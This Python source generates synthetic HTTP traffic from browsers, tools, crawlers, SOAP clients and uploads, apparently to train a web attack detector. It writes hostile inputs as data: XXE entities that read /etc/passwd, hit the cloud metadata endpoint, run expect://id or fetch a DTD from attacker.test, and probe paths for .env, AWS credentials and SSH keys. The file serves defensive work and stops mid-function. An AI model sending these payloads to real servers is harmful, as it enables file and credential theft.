# SPDX-License-Identifier: Apache-2.0
"""Requests from the clients the other training sources lack (ADR 0036).

The data audit of m14 (ADR 0035) found 26 kinds of normal traffic that reference traffic has
often and training never showed as normal: HEAD and OPTIONS requests, PUT, PATCH and DELETE
calls to JSON APIs, XML (SOAP, XML-RPC, feeds), uploads, crawlers, scripts and command-line
tools, health checks, webhooks and mobile apps. The first m15 audit added site forms and
analytics beacons; m16 added the site root and front controllers with generic parameters
(ADR 0037). A model that never saw them as normal flags them. This generates them, and
injects attacks into the same shapes in about a quarter of the
rows (close to the corpus's overall share, so no shape leans towards either label). Payloads
come from ``merlon_train.synthetic`` with its train/test split: odd payload indexes and the
test-only rewrites appear only in test rows.

Everything is generated; there is no real traffic. Hosts and browser identities come from
``merlon_train.synthetic``, which the fresh browser test (``merlon_train.browser_fresh``) is
kept apart from.
"""

from __future__ import annotations

import json
import random
import re
import string
import urllib.parse
from collections.abc import Callable, Iterator
from dataclasses import dataclass
from xml.sax.saxutils import escape

from merlon_train import synthetic
from merlon_train.synthetic import Row

ATTACK_FRACTION = 0.25
PAYLOAD_CATEGORIES = ("sqli", "xss", "rce", "path_traversal", "ssrf")

TOOLS = [
    "curl/7.88.1",
    "curl/8.5.0",
    "curl/8.11.1",
    "python-requests/2.31.0",
    "python-requests/2.32.3",
    "python-httpx/0.27.2",
    "Python/3.12 aiohttp/3.10.10",
    "Go-http-client/1.1",
    "Go-http-client/2.0",
    "okhttp/4.12.0",
    "axios/1.7.7",
    "node-fetch/1.0 (+https://github.com/bitinn/node-fetch)",
    "node",
    "Java/17.0.12",
    "Java-http-client/21.0.4",
    "Apache-HttpClient/4.5.14 (Java/17.0.9)",
    "PostmanRuntime/7.42.0",
    "insomnia/10.1.1",
    "HTTPie/3.2.3",
    "Wget/1.21.4",
    "Ruby",
    "Faraday v2.12.0",
    "GuzzleHttp/7",
    "libwww-perl/6.77",
    "k6/0.54.0 (https://k6.io/)",
]
MONITORS = [
    "UptimeRobot/2.0 (http://www.uptimerobot.com/)",
    "Pingdom.com_bot_version_1.4_(http://www.pingdom.com/)",
    "Mozilla/5.0 (compatible; StatusCake)",
    "Site24x7",
    "Checkly/1.0 (https://www.checklyhq.com)",
    "W3C-checklink/4.81 libwww-perl/6.77",
    "LinkChecker/10.5",
]
HEALTH_CHECKERS = [
    "kube-probe/1.29",
    "kube-probe/1.31",
    "ELB-HealthChecker/2.0",
    "GoogleHC/1.0",
    "Consul Health Check",
    "Prometheus/2.53.1",
    "Blackbox Exporter/0.25.0",
    "Datadog Agent/7.57.2",
    "Zabbix",
    "check_http/v2.4.6 (nagios-plugins 2.4.6)",
    "Envoy/HC",
]
CRAWLERS = [
    "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)",
    "Mozilla/5.0 (Linux; Android 6.0.1; Nexus 5X Build/MMB29P) AppleWebKit/537.36 (KHTML, like "
    "Gecko) Chrome/131.0.6778.204 Mobile Safari/537.36 (compatible; Googlebot/2.1; "
    "+http://www.google.com/bot.html)",
    "Mozilla/5.0 AppleWebKit/537.36 (KHTML, like Gecko; compatible; bingbot/2.0; "
    "+http://www.bing.com/bingbot.htm) Chrome/116.0.1938.76 Safari/537.36",
    "DuckDuckBot/1.1; (+http://duckduckgo.com/duckduckbot.html)",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_5) AppleWebKit/605.1.15 (KHTML, like Gecko) "
    "Version/13.1.1 Safari/605.1.15 (Applebot/0.1; +http://www.apple.com/go/applebot)",
    "Mozilla/5.0 (compatible; YandexBot/3.0; +http://yandex.com/bots)",
    "Mozilla/5.0 (compatible; Baiduspider/2.0; +http://www.baidu.com/search/spider.html)",
    "facebookexternalhit/1.1 (+http://www.facebook.com/externalhit_uatext.php)",
    "Twitterbot/1.0",
    "LinkedInBot/1.0 (compatible; Mozilla/5.0; Apache-HttpClient +http://www.linkedin.com)",
    "Slackbot-LinkExpanding 1.0 (+https://api.slack.com/robots)",
    "Mozilla/5.0 (compatible; Discordbot/2.0; +https://discordapp.com)",
    "Mozilla/5.0 (compatible; AhrefsBot/7.0; +http://ahrefs.com/robot/)",
    "Mozilla/5.0 (compatible; SemrushBot/7~bl; +http://www.semrush.com/bot.html)",
    "Mozilla/5.0 (compatible; PetalBot;+https://webmaster.petalsearch.com/site/petalbot)",
    "Mozilla/5.0 AppleWebKit/537.36 (KHTML, like Gecko; compatible; GPTBot/1.2; "
    "+https://openai.com/gptbot)",
    "CCBot/2.0 (https://commoncrawl.org/faq/)",
    "Mozilla/5.0 (compatible; Amazonbot/0.1; +https://developer.amazon.com/support/amazonbot)",
]
FEED_READERS = [
    "Feedly/1.0 (+http://www.feedly.com/fetcher.html; 3 subscribers)",
    "NewsBlur Feed Fetcher - 12 subscribers - https://www.newsblur.com/site/1234/shop",
    "Inoreader/1.0 (+http://www.inoreader.com/feed-fetcher; 2 subscribers)",
    "FreshRSS/1.24.3 (Linux; https://freshrss.org)",
    "Tiny Tiny RSS/23.04 (https://tt-rss.org/)",
]
SOAP_CLIENTS = [
    "Mozilla/4.0 (compatible; MSIE 6.0; MS Web Services Client Protocol 4.0.30319.42000)",
    "Apache-HttpClient/4.5.14 (Java/17.0.9)",
    "PHP-SOAP/8.2.12",
    "Apache CXF 3.6.2",
    "Zeep/4.2.1 (www.python-zeep.org)",
]
_PHONES = ["Pixel 8", "Pixel 7a", "SM-S921B", "SM-A546B", "moto g54", "CPH2581"]

_ALNUM = string.ascii_letters + string.digits


def _hex(rng: random.Random, n: int) -> str:
    return "".join(rng.choice("0123456789abcdef") for _ in range(n))


def _uuid(rng: random.Random) -> str:
    h = _hex(rng, 32)
    return f"{h[:8]}-{h[8:12]}-{h[12:16]}-{h[16:20]}-{h[20:]}"


def _ident(rng: random.Random) -> str:
    r = rng.random()
    return str(rng.randint(1, 99999)) if r < 0.6 else _uuid(rng) if r < 0.85 else _hex(rng, 24)


def _slug(rng: random.Random) -> str:
    return "-".join(rng.sample(synthetic._WORDS, rng.randint(1, 3)))


def _token(rng: random.Random) -> str:
    return "".join(rng.choice(_ALNUM) for _ in range(rng.randint(24, 48)))


def _app_ua(rng: random.Random) -> str:
    v = f"{rng.randint(3, 6)}.{rng.randint(0, 12)}.{rng.randint(0, 9)}"
    r = rng.random()
    if r < 0.3:
        return f"ShopApp/{v} (iPhone; iOS {rng.randint(16, 18)}.{rng.randint(0, 6)}; Scale/3.00)"
    if r < 0.5:
        return f"ShopApp/{v} (Android {rng.randint(11, 15)}; {rng.choice(_PHONES)})"
    if r < 0.7:
        return f"okhttp/4.{rng.randint(9, 12)}.{rng.randint(0, 3)}"
    if r < 0.85:
        return (
            f"ShopApp/{rng.randint(300, 700)} CFNetwork/"
            f"{rng.choice(['1410.0.3', '1494.0.7', '1498.700.2'])} "
            f"Darwin/{rng.choice(['22.6.0', '23.4.0', '24.0.0'])}"
        )
    return f"Dart/{rng.choice(['3.3', '3.4', '3.5'])} (dart:io)"


def _scheme(host: str) -> str:
    return "http" if host[0].isdigit() or host.startswith("localhost") else "https"


def _own(host: str) -> str:
    return f"{_scheme(host)}://{host}"


def _other_host(rng: random.Random, host: str) -> str:
    return rng.choice([h for h in synthetic._HOSTS if h != host])


def _referer(rng: random.Random, host: str, other: float = 0.25) -> str | None:
    r = rng.random()
    if r < other:
        return rng.choice(synthetic._OTHER_SITES)
    if r < 0.85:
        return f"{_own(host)}/{rng.choice(synthetic._REFERER_PATHS)}"
    return None


def _browser(
    rng: random.Random,
    host: str,
    *,
    accept: str | None,
    cookie: float,
    referer: str | None = None,
    origin: str | None = None,
    xhr: bool = False,
    ua: str | None = None,
) -> list[list[str]]:
    """A browser's headers; ``accept`` None is a script that sends a browser's user agent."""
    ua = ua or synthetic._browser_ua(rng)
    h = [["host", host], ["user-agent", ua]]
    if accept is not None:
        h.append(["accept", accept])
    if rng.random() < 0.85:
        h.append(["accept-language", rng.choice(synthetic._LANGUAGES)])
    if rng.random() < 0.85:
        h.append(["accept-encoding", rng.choice(["gzip, deflate, br", "gzip, deflate, br, zstd"])])
    if rng.random() < 0.3:
        h.append(["connection", "keep-alive"])
    if "Firefox/" in ua and rng.random() < 0.5:
        h.append(["te", "trailers"])
    if xhr:
        h.append(["x-requested-with", "XMLHttpRequest"])
    if referer:
        h.append(["referer", referer])
    if origin:
        h.append(["origin", origin])
    if rng.random() < cookie:
        h.append(["cookie", f"sid={_hex(rng, 32)}; theme={rng.choice(['light', 'dark'])}"])
    return h


def _tool(
    rng: random.Random, host: str, ua: str, *, accept: str | None, bearer: float = 0.0
) -> list[list[str]]:
    h = [["host", host], ["user-agent", ua]]
    if accept is not None:
        h.append(["accept", accept])
    if rng.random() < 0.4:
        h.append(["accept-encoding", rng.choice(["gzip", "gzip, deflate", "identity"])])
    if rng.random() < 0.3:
        h.append(["connection", rng.choice(["keep-alive", "close"])])
    if rng.random() < bearer:
        h.append(["authorization", f"Bearer {_token(rng)}"])
    return h


def _query(pairs: list[tuple[str, str]], raw: str | None = None) -> str:
    """``k=v&...``; ``raw`` names the parameter whose value is already encoded (a payload)."""
    out = []
    for k, v in pairs:
        safe = "%" if k == raw else ""
        out.append(f"{k}={urllib.parse.quote(v, safe=safe)}")
    return "&".join(out)


def _with_body(headers: list[list[str]], ctype: str | None, body: str) -> list[list[str]]:
    if ctype:
        headers.append(["content-type", ctype])
    headers.append(["content-length", str(len(body.encode()))])
    return headers


@dataclass
class Injection:
    """What an attack row carries: a payload string, a tamper (business logic) or a doctype
    (XXE), and where it came from."""

    category: str
    severity: int
    value: str = ""
    tamper: dict | None = None
    doctype: str | None = None
    idx: int | None = None
    pool: str = "payload"  # what ``idx`` indexes: payload (synthetic.PAYLOADS), xxe or probe
    where: str = "body"  # set by the builders: query, path, header or body


def _inject_header(rng: random.Random, headers: list[list[str]], inj: Injection) -> None:
    """A payload in the user agent (as log4shell and shellshock probes do) or the referer (a
    request-forgery URL only there)."""
    value = inj.value
    name = (
        "referer" if inj.category == "ssrf" else rng.choice(["user-agent", "user-agent", "referer"])
    )
    current = dict(headers).get(name, "")
    if name == "user-agent" and current and rng.random() < 0.5:
        value = f"{current} {value}"
    headers[:] = [h for h in headers if h[0] != name] + [[name, value]]


# Parameter names that carry payloads; normal requests use them too (_benign_pairs).
_QUERY_NAMES = ["q", "redirect", "next", "return_to", "file", "page", "lang", "id", "url", "ref"]


def _get_target(
    rng: random.Random,
    path: str,
    pairs: list[tuple[str, str]],
    inj: Injection | None,
    names: list[str] = _QUERY_NAMES,
) -> tuple[str, str]:
    """``(target, where)``: the path and query, with a payload in a query value (one of
    ``names``), the path or (left to the caller) a header."""
    where = "none"
    if inj is not None and inj.value:
        where = inj.where = rng.choice(["query", "query", "query", "path", "header"])
        if where == "query":
            name = rng.choice(names)
            pairs = [p for p in pairs if p[0] != name] + [(name, inj.value)]
            return f"{path}?{_query(pairs, raw=name)}", where
        if where == "path":
            path = path.rstrip("/") + "/" + urllib.parse.quote(inj.value, safe="%/")
    return (f"{path}?{_query(pairs)}" if pairs else path), where


# Kinds of traffic. Each builder returns a request; with an Injection it carries the attack.

_PAGES: list[Callable[[random.Random], str]] = [
    lambda r: "/",
    lambda r: "/products",
    lambda r: f"/products/{_slug(r)}",
    lambda r: f"/category/{r.choice(synthetic._WORDS)}",
    lambda r: "/about",
    lambda r: "/contact",
    lambda r: "/cart",
    lambda r: "/account",
    lambda r: f"/blog/{_slug(r)}",
    lambda r: f"/help/{r.choice(synthetic._WORDS)}",
    lambda r: f"/en-au/{r.choice(synthetic._WORDS)}",
    lambda r: "/search",
]


_PUBLIC_HOSTS = [h for h in synthetic._HOSTS if not h[0].isdigit() and "localhost" not in h]


def _benign_pairs(rng: random.Random, none: float) -> list[tuple[str, str]]:
    """A normal query (none with probability ``none``): paging, sorting, campaign tags, a
    search, and the parameter names attacks use, with ordinary values."""
    if rng.random() < none:
        return []
    r = rng.random()
    if r < 0.2:
        return [("page", str(rng.randint(2, 30)))]
    if r < 0.32:
        return [
            ("sort", rng.choice(["price", "newest", "rating"])),
            ("dir", rng.choice(["asc", "desc"])),
        ]
    if r < 0.46:
        return [
            ("utm_source", rng.choice(["newsletter", "google", "facebook", "partner"])),
            ("utm_medium", rng.choice(["email", "cpc", "social"])),
            ("utm_campaign", _slug(rng)),
        ]
    if r < 0.6:
        return [("q", synthetic._benign_value(rng))]
    if r < 0.72:
        name = rng.choice(["next", "redirect", "return_to"])
        return [(name, rng.choice(["/account", "/cart", "/checkout", "/orders/", "/"]))]
    if r < 0.8:
        return [("lang", rng.choice(["en", "de", "fr", "ja", "en-AU"]))]
    if r < 0.87:
        return [("ref", rng.choice(["homepage", "footer", "email", "partner", "app"]))]
    if r < 0.94:
        return [("id", str(rng.randint(1, 99999)))]
    if r < 0.97:
        return [("file", f"{_slug(rng)}.pdf")]
    return [("url", f"https://{rng.choice(_PUBLIC_HOSTS)}/products/{_slug(rng)}")]


def page(rng: random.Random, inj: Injection | None) -> dict:
    """A browser page load: often bare, sometimes with paging, sorting or campaign tags."""
    host = rng.choice(synthetic._HOSTS)
    target, where = _get_target(rng, rng.choice(_PAGES)(rng), _benign_pairs(rng, 0.5), inj)
    accept = rng.choice(synthetic._PAGE_ACCEPT)
    headers = _browser(rng, host, accept=accept, cookie=0.6, referer=_referer(rng, host))
    if where == "header" and inj is not None:
        _inject_header(rng, headers, inj)
    return {"method": "GET", "target": target, "headers": headers, "body": ""}


_ASSETS: list[Callable[[random.Random], tuple[str, str]]] = [
    lambda r: (f"/static/js/app.{_hex(r, 8)}.js", "*/*"),
    lambda r: (f"/static/js/chunk-{_hex(r, 6)}.js", "*/*"),
    lambda r: (f"/assets/css/main.{_hex(r, 8)}.css", "text/css,*/*;q=0.1"),
    lambda r: (f"/images/{r.choice(synthetic._WORDS)}.jpg", "image/avif,image/webp,*/*"),
    lambda r: (f"/images/products/{r.randint(1, 9999)}.webp", "image/avif,image/webp,*/*"),
    lambda r: ("/fonts/inter-var.woff2", "*/*"),
    lambda r: ("/favicon.ico", "image/avif,image/webp,image/png,*/*"),
    lambda r: ("/manifest.json", "*/*"),
    lambda r: (f"/static/media/logo.{_hex(r, 8)}.svg", "image/avif,image/webp,*/*"),
    lambda r: ("/robots.txt", "text/plain,*/*"),
]


def static(rng: random.Random, inj: Injection | None) -> dict:
    """Scripts, styles, images and fonts a page pulls in, and file downloads."""
    host = rng.choice(synthetic._HOSTS)
    path, accept = rng.choice(_ASSETS)(rng)
    pairs = [("v", str(rng.randint(1, 400)))] if rng.random() < 0.3 else []
    names = _QUERY_NAMES
    if rng.random() < 0.25:
        path, accept = "/static/download", rng.choice(["*/*", synthetic._PAGE_ACCEPT[0]])
        pairs, names = [("file", f"{_slug(rng)}.pdf")], ["file", "path", "name"]
    target, where = _get_target(rng, path, pairs, inj, names)
    headers = _browser(rng, host, accept=accept, cookie=0.5, referer=f"{_own(host)}/")
    if where == "header" and inj is not None:
        _inject_header(rng, headers, inj)
    return {"method": "GET", "target": target, "headers": headers, "body": ""}


# Files that must not be served (index parity splits them between train and test, like the
# payload pools).
PROBES = [
    "/.env",
    "/.git/config",
    "/wp-config.php.bak",
    "/.aws/credentials",
    "/.ssh/id_rsa",
    "/web.config",
    "/.htaccess",
    "/server-status/../../etc/passwd",
    "/.env.production",
    "/.git/HEAD",
    "/wp-config.php~",
    "/.ssh/authorized_keys",
    "/app/.env",
    "/config/../../../etc/shadow",
    # Backup, config, log and dump files (CSIC's static attacks are dropped, ADR 0036)
    "/index.php.bak",
    "/login.jsp.old",
    "/includes/config.inc",
    "/backup/db.sql",
    "/admin/config.php.save",
    "/.index.php.swp",
    "/app/settings.py.orig",
    "/config/database.yml.bak",
    "/logs/error.log",
    "/site/default.aspx~",
    "/WEB-INF/web.xml.old",
    "/data/users.mdb",
]


def head(rng: random.Random, inj: Injection | None) -> dict:
    """HEAD requests: uptime monitors, link checkers, crawlers and ``curl -I``. Attacks are
    probes for files that must not be served."""
    host = rng.choice(synthetic._HOSTS)
    r = rng.random()
    if r < 0.4:
        ua, accept = rng.choice(MONITORS), rng.choice([None, "*/*"])
    elif r < 0.6:
        ua, accept = rng.choice(CRAWLERS), rng.choice(["*/*", "text/html"])
    elif r < 0.75:
        ua, accept = rng.choice(TOOLS), "*/*"
    else:
        accept = rng.choice(synthetic._PAGE_ACCEPT) if rng.random() < 0.6 else "*/*"
        ua = synthetic._browser_ua(rng)
    path = rng.choice([*(p(rng) for p in _PAGES[:4]), f"/downloads/{_slug(rng)}.pdf"])
    headers = _tool(rng, host, ua, accept=accept)
    pairs = _benign_pairs(rng, 0.65)
    target = f"{path}?{_query(pairs)}" if pairs else path
    if inj is not None:
        if inj.value:
            target, where = _get_target(rng, path, pairs, inj)
            if where == "header":
                _inject_header(rng, headers, inj)
        else:
            target, inj.where = PROBES[inj.idx or 0], "path"
    return {"method": "HEAD", "target": target, "headers": headers, "body": ""}


_API_PATHS: list[Callable[[random.Random], str]] = [
    lambda r: f"/api/v1/orders/{_ident(r)}",
    lambda r: f"/api/cart/items/{r.randint(1, 999)}",
    lambda r: f"/api/v2/projects/{_uuid(r)}",
    lambda r: f"/api/v1/users/{_ident(r)}",
    lambda r: "/api/settings",
    lambda r: f"/api/addresses/{r.randint(1, 9999)}",
    lambda r: "/api/profile",
    lambda r: f"/api/v1/products/{r.randint(1, 99999)}",
    lambda r: "/graphql",
]


def options(rng: random.Random, inj: Injection | None) -> dict:
    """CORS preflights: a browser on one host asking before it calls an API on another."""
    host = rng.choice(synthetic._HOSTS)
    pairs = rng.choice([[("limit", "20")], [("fields", "id,name")], [("page", "2")]])
    pairs = pairs if rng.random() < 0.55 else []
    target, where = _get_target(rng, rng.choice(_API_PATHS)(rng), pairs, inj)
    if rng.random() < 0.75:
        origin = _own(_other_host(rng, host))
        accept = rng.choice(["*/*", "*/*", None, "application/json"])
        headers = _browser(rng, host, accept=accept, cookie=0.0, origin=origin)
        headers = [h for h in headers if h[0] != "accept-language" or rng.random() < 0.5]
    else:
        headers = _tool(rng, host, rng.choice(TOOLS), accept=rng.choice([None, "*/*", "*/*"]))
    if where == "header" and inj is not None:
        _inject_header(rng, headers, inj)
    return {"method": "OPTIONS", "target": target, "headers": headers, "body": ""}


def _api_object(rng: random.Random) -> dict:
    """A JSON object an API client sends: never with keys that read as tampering."""
    first = rng.choice(synthetic._FIRST)
    return rng.choice(
        [
            {"qty": rng.randint(1, 6), "note": synthetic._benign_value(rng)},
            {"name": first.title(), "email": f"{first}{rng.randint(1, 99)}@example.com"},
            {
                "line1": f"{rng.randint(1, 300)} {rng.choice(synthetic._WORDS).title()} St",
                "city": rng.choice(["Sydney", "Hobart", "Perth"]),
                "postcode": str(rng.randint(2000, 7999)),
            },
            {"title": synthetic._benign_value(rng), "archived": rng.choice([True, False])},
            {
                "theme": rng.choice(["light", "dark"]),
                "newsletter": rng.choice([True, False]),
                "language": rng.choice(["en-AU", "en-GB", "de-DE"]),
            },
            {"status": rng.choice(["open", "closed", "pending"]), "priority": rng.randint(1, 4)},
            {"role": rng.choice(["viewer", "editor", "member"]), "team": _slug(rng)},
            {"price": round(rng.uniform(1, 400), 2), "currency": rng.choice(["AUD", "USD", "EUR"])},
        ]
    )


def _json_client(rng: random.Random, host: str, *, write: bool) -> list[list[str]]:
    """An SPA in a browser (cookie or token) or a script with a token."""
    if rng.random() < 0.5:
        accept = rng.choice(synthetic._API_ACCEPT)
        origin = _own(host) if rng.random() < 0.7 else _own(_other_host(rng, host))
        h = _browser(
            rng,
            host,
            accept=accept,
            cookie=0.7,
            referer=f"{_own(host)}/{rng.choice(synthetic._REFERER_PATHS)}",
            origin=origin if write else None,
            xhr=rng.random() < 0.3,
        )
        if rng.random() < 0.3:
            h.append(["authorization", f"Bearer {_token(rng)}"])
        return h
    return _tool(
        rng,
        host,
        rng.choice(TOOLS),
        accept=rng.choice(["application/json", "*/*", None]),
        bearer=0.7,
    )


def api_write(rng: random.Random, inj: Injection | None) -> dict:
    """PUT, PATCH and DELETE calls to JSON APIs (merge patches and JSON Patch documents)."""
    host = rng.choice(synthetic._HOSTS)
    method = rng.choice(["PUT", "PATCH", "PATCH", "DELETE"])
    if method == "DELETE" and inj is not None and inj.tamper:
        method = "PATCH"  # a tamper needs a body
    path = rng.choice(_API_PATHS)(rng)
    headers = _json_client(rng, host, write=True)
    body, ctype = "", None
    if method == "DELETE":
        if inj is not None and inj.value:
            return api_read(rng, inj, method="DELETE")
    elif method == "PATCH" and not (inj is not None and inj.tamper) and rng.random() < 0.3:
        field = rng.choice(["qty", "status", "title", "archived"])
        value = {
            "qty": rng.randint(1, 5),
            "status": "closed",
            "title": _slug(rng),
            "archived": True,
        }
        if inj is not None:
            field, value[field] = rng.choice(["status", "title"]), inj.value
        ops = [{"op": "replace", "path": f"/{field}", "value": value[field]}]
        if rng.random() < 0.3:
            ops.append({"op": "remove", "path": f"/tags/{rng.randint(0, 4)}"})
        body, ctype = json.dumps(ops), "application/json-patch+json"
    else:
        obj = _api_object(rng)
        if rng.random() < RICH_TEXT_SHARE:
            obj["description"] = synthetic.rich_text(rng)  # a CMS or product editor (ADR 0038)
        if inj is not None and inj.tamper:
            obj.update(inj.tamper)
        elif inj is not None:
            obj[rng.choice(["note", "name", "title", "comment", "url", "file"])] = inj.value
        ctype = (
            "application/merge-patch+json"
            if method == "PATCH" and rng.random() < 0.3
            else rng.choice(["application/json", "application/json; charset=utf-8"])
        )
        body = json.dumps(obj)
    if body:
        _with_body(headers, ctype, body)
    return {"method": method, "target": path, "headers": headers, "body": body}


def api_read(rng: random.Random, inj: Injection | None, method: str = "GET") -> dict:
    """GET calls to JSON APIs from scripts, tools and single-page apps."""
    host = rng.choice(synthetic._HOSTS)
    r = rng.random()
    if r < 0.3:
        path, pairs = (
            "/api/v1/products",
            [
                ("limit", str(rng.choice([20, 50, 100]))),
                ("offset", str(rng.randint(0, 40) * 50)),
            ],
        )
    elif r < 0.5:
        path, pairs = rng.choice(_API_PATHS[:-1])(rng), []
    elif r < 0.65:
        path, pairs = "/api/v2/search", [("q", synthetic._benign_value(rng))]
    elif r < 0.8:
        path = "/api/v1/users/me"
        pairs = [("fields", "id,name,email")] if rng.random() < 0.3 else []
    else:
        since = f"2026-{rng.randint(1, 12):02d}-{rng.randint(1, 28):02d}T00:00:00Z"
        path, pairs = "/api/v1/orders", [("updated_since", since)]
    target, where = _get_target(rng, path, pairs, inj)
    headers = _json_client(rng, host, write=False)
    if where == "header" and inj is not None:
        _inject_header(rng, headers, inj)
    return {"method": method, "target": target, "headers": headers, "body": ""}


_SOAP_OPS = {
    "GetOrder": ["orderId"],
    "GetStock": ["sku", "warehouse"],
    "UpdateCustomer": ["customerId", "name", "phone"],
    "ListInvoices": ["accountId", "from", "to"],
    "CheckAvailability": ["sku", "postcode"],
}
_XXE = [
    ('<!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]>', "path_traversal", 5),
    ('<!DOCTYPE r [<!ENTITY x SYSTEM "http://169.254.169.254/latest/meta-data/">]>', "ssrf", 5),
    ('<!DOCTYPE r [<!ENTITY x SYSTEM "file:///c:/windows/win.ini">]>', "path_traversal", 5),
    ('<!DOCTYPE r [<!ENTITY % p SYSTEM "http://attacker.test/x.dtd"> %p;]>', "ssrf", 4),
    (
        '<!DOCTYPE r [<!ENTITY x SYSTEM "php://filter/convert.base64-encode/resource=index.php">]>',
        "path_traversal",
        4,
    ),
    ('<!DOCTYPE r [<!ENTITY x SYSTEM "http://localhost:8080/admin">]>', "ssrf", 4),
    ('<!DOCTYPE r [<!ENTITY x SYSTEM "expect://id">]>', "rce", 5),
    ('<!DOCTYPE r [<!ENTITY x SYSTEM "file:///proc/self/environ">]>', "path_traversal", 4),
]


def _field_value(rng: random.Random, name: str) -> str:
    if name in ("orderId", "customerId", "accountId"):
        return str(rng.randint(1000, 99999))
    if name == "sku":
        return f"{rng.choice(string.ascii_uppercase)}{rng.randint(100, 999)}-{rng.randint(1, 9)}"
    if name in ("from", "to"):
        return f"2026-{rng.randint(1, 12):02d}-{rng.randint(1, 28):02d}"
    if name == "postcode":
        return str(rng.randint(2000, 7999))
    if name == "phone":
        return f"04{rng.randint(10000000, 99999999)}"
    if name == "warehouse":
        return rng.choice(["SYD1", "MEL2", "BNE1"])
    if name == "qty":
        return str(rng.randint(1, 9))
    return synthetic._benign_value(rng)


def _xml_fields(
    rng: random.Random, names: list[str], inj: Injection | None
) -> tuple[dict[str, str], str]:
    values = {n: _field_value(rng, n) for n in names}
    entity = ""
    if inj is not None and inj.doctype:
        values[rng.choice(names)] = "&x;"
        entity = inj.doctype
    elif inj is not None:
        values[rng.choice(names)] = inj.value
    return values, entity


def _element(name: str, value: str) -> str:
    return f"<{name}>{value if value == '&x;' else escape(value)}</{name}>"


# What an API client or a page's script asks for when it posts XML (jQuery's ``dataType: "xml"``
# sends the second).
_XML_ACCEPT = ["application/xml", "application/xml, text/xml, */*; q=0.01", "text/xml"]


def xml(rng: random.Random, inj: Injection | None) -> dict:
    """SOAP and XML-RPC calls, XML documents posted to an API, and feed and sitemap fetches."""
    host = rng.choice(synthetic._HOSTS)
    r = rng.random()
    if r < 0.25 and (inj is None or inj.value):
        target = rng.choice(["/feed", "/rss.xml", "/atom.xml", "/sitemap.xml", "/blog/feed/"])
        target, where = _get_target(rng, target, [], inj)
        ua = rng.choice(FEED_READERS + CRAWLERS[:3])
        accept = "application/rss+xml, application/atom+xml, application/xml;q=0.9, */*;q=0.8"
        headers = _tool(rng, host, ua, accept=accept)
        if where == "header" and inj is not None:
            _inject_header(rng, headers, inj)
        return {"method": "GET", "target": target, "headers": headers, "body": ""}
    decl = '<?xml version="1.0" encoding="utf-8"?>'
    if r < 0.6:
        op = rng.choice(list(_SOAP_OPS))
        values, entity = _xml_fields(rng, _SOAP_OPS[op], inj)
        inner = "".join(_element(n, v) for n, v in values.items())
        body = (
            f'{decl}{entity}<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">'
            f'<soap:Body><{op} xmlns="http://example.com/ws">{inner}</{op}></soap:Body>'
            "</soap:Envelope>"
        )
        target = rng.choice(["/ws/orders", "/services/StockService", "/soap/customer"])
        ctype = rng.choice(["text/xml; charset=utf-8", "application/soap+xml; charset=utf-8"])
        headers = _tool(rng, host, rng.choice(SOAP_CLIENTS), accept=rng.choice([None, "text/xml"]))
    elif r < 0.75:
        values, entity = _xml_fields(rng, ["orderId"], inj)
        method = rng.choice(["orders.getStatus", "stock.check", "catalog.listCategories"])
        body = (
            f"{decl}{entity}<methodCall><methodName>{method}</methodName><params><param><value>"
            f"{_element('string', values['orderId'])}</value></param></params></methodCall>"
        )
        target, ctype = "/xmlrpc", "text/xml"
        headers = _tool(rng, host, rng.choice(TOOLS), accept=rng.choice([None, "text/xml"]))
    else:
        values, entity = _xml_fields(rng, ["sku", "qty", "note"], inj)
        inner = "".join(_element(n, v) for n, v in values.items())
        body = f"{decl}{entity}<order>{inner}</order>"
        target = rng.choice(["/api/orders", "/api/v1/import", "/api/stock/levels"])
        ctype = rng.choice(["application/xml", "text/xml"])
        accept = rng.choice(_XML_ACCEPT)
        if rng.random() < 0.5:
            # A page's script posting XML, often without a session (a public order form).
            headers = _browser(
                rng,
                host,
                accept=accept,
                cookie=0.4,
                referer=f"{_own(host)}/{rng.choice(synthetic._REFERER_PATHS)}",
                origin=_own(host),
                xhr=rng.random() < 0.5,
            )
        else:
            headers = _json_client(rng, host, write=True)
            headers = [h for h in headers if h[0] != "accept"] + [["accept", accept]]
    _with_body(headers, ctype, body)
    return {"method": "POST", "target": target, "headers": headers, "body": body}


_FILES = [
    ("IMG_{n}.jpg", "image/jpeg"),
    ("photo-{n}.png", "image/png"),
    ("invoice-2026-{m}.pdf", "application/pdf"),
    ("products-{n}.csv", "text/csv"),
    ("resume_{n}.docx", "application/vnd.openxmlformats-officedocument.wordprocessingml.document"),
    ("scan {n}.heic", "image/heic"),
]


def _multipart(
    rng: random.Random, parts: list[tuple[str, str | None, str | None, str]]
) -> tuple[str, str]:
    if rng.random() < 0.7:
        boundary = "----WebKitFormBoundary" + "".join(rng.choice(_ALNUM) for _ in range(16))
    else:
        boundary = "-" * 24 + _hex(rng, 16)
    out = []
    for name, filename, ctype, content in parts:
        disposition = f'Content-Disposition: form-data; name="{name}"'
        if filename is not None:
            disposition += f'; filename="{filename}"'
        head = disposition + (f"\r\nContent-Type: {ctype}" if ctype else "")
        out.append(f"--{boundary}\r\n{head}\r\n\r\n{content}\r\n")
    return f"multipart/form-data; boundary={boundary}", "".join(out) + f"--{boundary}--\r\n"


def upload(rng: random.Random, inj: Injection | None) -> dict:
    """File uploads from a browser form or a script: avatars, attachments, imports."""
    host = rng.choice(synthetic._HOSTS)
    pattern, ftype = rng.choice(_FILES)
    filename = pattern.format(n=rng.randint(1, 9999), m=f"{rng.randint(1, 12):02d}")
    content = "".join(rng.choice(_ALNUM) for _ in range(rng.randint(40, 1500)))
    fields = [("description", synthetic._benign_value(rng))] if rng.random() < 0.6 else []
    if inj is not None:
        if inj.category == "path_traversal" and rng.random() < 0.7:
            filename = inj.value
        else:
            fields = [("description", inj.value)]
    parts = [("file", filename, ftype, content)] + [(k, None, None, v) for k, v in fields]
    rng.shuffle(parts)
    ctype, body = _multipart(rng, parts)
    target = rng.choice(["/account/avatar", "/api/uploads", "/support/attachments", "/import/csv"])
    if rng.random() < 0.75:
        headers = _browser(
            rng,
            host,
            accept=rng.choice(synthetic._API_ACCEPT + synthetic._PAGE_ACCEPT[:1]),
            cookie=0.85,
            referer=f"{_own(host)}/account",
            origin=_own(host),
        )
    else:
        headers = _tool(rng, host, rng.choice(TOOLS), accept="*/*", bearer=0.8)
